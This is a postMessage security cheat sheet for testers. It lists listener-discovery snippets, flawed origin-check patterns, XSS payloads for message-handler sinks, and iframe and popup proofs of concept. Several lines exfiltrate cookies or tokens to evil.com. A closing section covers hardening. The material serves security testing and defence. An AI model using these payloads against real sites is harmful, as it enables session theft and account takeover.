---
title: "postMessage Security Cheat Sheet: Origins and DOM XSS Sinks"
description: >-
  postMessage security tests for listener discovery, origin validation, sender checks, DOM XSS sinks and cross-window messaging workflows.
icon: paper-plane
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# postMessage Security

## postMessage Security — Cheat Sheet

{% hint style="info" %}
**What is postMessage Security?**

postMessage lets browser windows communicate across origins. Receivers must validate who sent a message and what its data means, while senders should target the intended origin; unsafe handlers can turn an untrusted message into an action or DOM injection.
{% endhint %}

<details open>

<summary>Listener Discovery &amp; Recon</summary>

{% code title="Static grep over JS source" overflow="wrap" %}
```javascript
window.addEventListener('message', ...) / window.onmessage =
```
{% endcode %}

{% code title="DevTools console (Chrome only)" overflow="wrap" %}
```text
getEventListeners(window)['message']
```
{% endcode %}

{% code title="Runtime hook, run at document-start" overflow="wrap" %}
```javascript
var _add=EventTarget.prototype.addEventListener;EventTarget.prototype.addEventListener=function(t,h,o){if(t==='message')console.log('listener:',h.toString());return _add.call(this,t,h,o)}
```
{% endcode %}

{% code title="DevTools console traffic capture" overflow="wrap" %}
```text
monitorEvents(window, 'message')
```
{% endcode %}

{% code title="Frame tree mapping" overflow="wrap" %}
```text
frames.length; for(let i=0;i<frames.length;i++)console.log(i, frames[i].location?.href)
```
{% endcode %}

{% code title="Capture outbound messages" overflow="wrap" %}
```javascript
window.addEventListener('message',e=>console.log('ORIGIN:',e.origin,'DATA:',e.data))
```
{% endcode %}

{% code title="Wildcard targetOrigin audit" overflow="wrap" %}
```text
Inspect .postMessage(data, '*') calls
```
{% endcode %}

</details>

<details open>

<summary>Missing / Weak Origin Validation</summary>

{% code title="No origin check at all" overflow="wrap" %}
```javascript
window.addEventListener('message', e => { handle(e.data) })  // no e.origin check
```
{% endcode %}

{% code title="indexOf / includes bypass" overflow="wrap" %}
```text
if (e.origin.indexOf('trusted.com') !== -1) { ... }
```
{% endcode %}

{% code title="endsWith suffix bypass" overflow="wrap" %}
```text
if (e.origin.endsWith('trusted.com')) { ... }
```
{% endcode %}

{% code title="Unanchored / unescaped regex" overflow="wrap" %}
```text
if (/trusted\.com/.test(e.origin)) { ... }
```
{% endcode %}

{% code title="null origin via sandboxed iframe" overflow="wrap" %}
```text
if (e.origin === 'null') { ... }  // attacker triggers from sandboxed iframe
```
{% endcode %}

{% code title="Origin OK but no e.source check" overflow="wrap" %}
```text
if (e.origin === location.origin) { ... }  // but handler also runs in an attacker-framed context
```
{% endcode %}

{% code title="Trusting body-supplied origin" overflow="wrap" %}
```text
// Handler trusts e.data.origin / e.data.from instead of e.origin
```
{% endcode %}

</details>

<details open>

<summary>DOM XSS Sinks in Message Handlers</summary>

{% code title="innerHTML / document.write sink" overflow="wrap" %}
```javascript
window.parent.postMessage('<img src=x onerror=alert(document.domain)>', '*')
```
{% endcode %}

{% code title="Structured payload to innerHTML" overflow="wrap" %}
```text
target.postMessage(JSON.stringify({html:'<svg onload=alert(document.cookie)>'}), '*')
```
{% endcode %}

{% code title="eval / Function() sink" overflow="wrap" %}
```text
win.postMessage('alert(document.domain)', '*')  // handler does eval(e.data)
```
{% endcode %}

{% code title="Dynamic function dispatch" overflow="wrap" %}
```text
target.postMessage({callback:'fetch(`//evil.com/?c=`+document.cookie)'}, '*')
```
{% endcode %}

{% code title="location / href sink" overflow="wrap" %}
```text
target.postMessage({action:'navigate', url:'javascript:alert(document.domain)'}, '*')
```
{% endcode %}

{% code title="iframe.src / jQuery $() sink" overflow="wrap" %}
```text
target.postMessage({src:'data:text/html,<script>alert(document.domain)</script>'}, '*')
```
{% endcode %}

{% code title="Client-side template injection" overflow="wrap" %}
```text
target.postMessage({tpl:'{{constructor.constructor(\'alert(1)\')()}}'}, '*')
```
{% endcode %}

</details>

<details open>

<summary>Cross-Window Exploitation PoCs</summary>

{% code title="iframe -&gt; child postMessage" overflow="wrap" %}
```html
<iframe src="https://target.example.com/widget" onload="this.contentWindow.postMessage('<img src=x onerror=alert(document.domain)>','*')"></iframe>
```
{% endcode %}

{% code title="window.open popup -&gt; postMessage" overflow="wrap" %}
```javascript
var w = window.open('https://target.example.com/cb'); setTimeout(()=>w.postMessage({action:'setToken',token:'<svg onload=alert(1)>'}, '*'), 1500)
```
{% endcode %}

{% code title="Forge origin &#x27;null&#x27;" overflow="wrap" %}
```html
<iframe sandbox="allow-scripts" src="https://target.example.com/widget" id=t></iframe><script>t.onload=()=>t.contentWindow.postMessage(PAYLOAD,'*')</script>
```
{% endcode %}

{% code title="opener-back exploitation" overflow="wrap" %}
```javascript
window.opener.postMessage({cmd:'updateProfile',bio:'<img src=x onerror=fetch(`//evil/?c=`+document.cookie)>'}, '*')
```
{% endcode %}

{% code title="Steal &#x27;*&#x27; broadcast secrets" overflow="wrap" %}
```text
addEventListener('message',e=>{if(e.data&&e.data.type==='token')fetch('//evil.com/x?t='+encodeURIComponent(e.data.token))});var i=document.createElement('iframe');i.src='https://target/embed';document.body.append(i);
```
{% endcode %}

{% code title="Sibling-frame fan-out" overflow="wrap" %}
```text
for(let i=0;i<frames.length;i++){frames[i].postMessage(PAYLOAD,'*')}
```
{% endcode %}

{% code title="Pivot via trusted allowlisted origin" overflow="wrap" %}
```text
// Burp: intercept the page, inject <script>parent.postMessage(...)</script> into a controlled subframe
```
{% endcode %}

</details>

<details open>

<summary>Bridges, RPC &amp; Stored Chains</summary>

{% code title="postMessage RPC method abuse" overflow="wrap" %}
```text
target.postMessage({jsonrpc:'2.0',method:'eval',params:['fetch(`//evil/?c=`+document.cookie)'],id:1}, '*')
```
{% endcode %}

{% code title="Read victim-origin storage" overflow="wrap" %}
```text
target.postMessage({method:'storage.get',key:'auth_token'}, '*'); // listen for the reply
```
{% endcode %}

{% code title="Config poisoning -&gt; API redirect" overflow="wrap" %}
```text
target.postMessage({type:'config',apiBase:'https://evil.com/'}, '*')
```
{% endcode %}

{% code title="Stored XSS -&gt; postMessage chain" overflow="wrap" %}
```text
// Stored XSS in name posts: profile.bio -> rendered, then bio runs parent.postMessage(evilCmd,'*')
```
{% endcode %}

{% code title="Cross-channel relay injection" overflow="wrap" %}
```text
ws.onmessage = e => top.postMessage(e.data, '*')  // relay sink
```
{% endcode %}

{% code title="Auto-resize library abuse" overflow="wrap" %}
```text
target.postMessage({event:'resize',height:9999,onComplete:'alert(document.domain)'}, '*')
```
{% endcode %}

</details>

<details open>

<summary>Detection, Tooling &amp; Hardening</summary>

{% code title="Burp DOM Invader" overflow="wrap" %}
```text
DOM Invader (Burp Suite) -> postMessage interception
```
{% endcode %}

{% code title="Dedicated PM research tools" overflow="wrap" %}
```text
postMessage-tracker / Posta (browser extension / proxy)
```
{% endcode %}

{% code title="Correct origin check" overflow="wrap" %}
```text
if (e.origin !== 'https://trusted.example.com') return;  // strict equality allowlist
```
{% endcode %}

{% code title="Verify e.source" overflow="wrap" %}
```text
if (e.source !== expectedIframe.contentWindow) return;
```
{% endcode %}

{% code title="Safe DOM rendering" overflow="wrap" %}
```text
el.textContent = data.message;  // not innerHTML
```
{% endcode %}

{% code title="Explicit targetOrigin on send" overflow="wrap" %}
```text
win.postMessage(data, 'https://trusted.example.com')  // explicit targetOrigin, never '*'
```
{% endcode %}

{% code title="Framing + CSP hardening" overflow="wrap" %}
```text
Content-Security-Policy: frame-ancestors 'self'; + X-Frame-Options: DENY
```
{% endcode %}

</details>
